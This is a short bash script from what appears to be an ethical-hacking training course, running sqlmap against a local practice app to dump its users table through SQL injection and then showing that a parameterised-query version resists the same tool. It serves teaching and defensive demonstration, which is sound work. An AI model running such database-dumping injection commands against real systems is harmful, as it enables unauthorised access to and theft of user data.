#!/usr/bin/env bash
# SQL injection on the local app, then the fixed version
# Tool: sqlmap | Chapter: 20
# Author: Dena Abu Laila - github.com/denaabulaila
# Ethical Hacking Diploma
# For authorised training only.
# shellcheck source=../lib/common.sh
. "$(dirname "${BASH_SOURCE[0]}")/../lib/common.sh"
banner 20 "SQL injection on the local app, then the fixed version"

need sqlmap
start_app
O=(--batch --flush-session --disable-coloring -v 0 --output-dir="$OUT/sqlmap")
note "Vulnerable page:"
show sqlmap -u "$APP/user?q=1" -p q --dbms=sqlite -T users --dump "${O[@]}"
note "Fixed page (parameterised query), same tool:"
show sqlmap -u "$APP/user-safe?q=1" -p q --dbms=sqlite "${O[@]}"
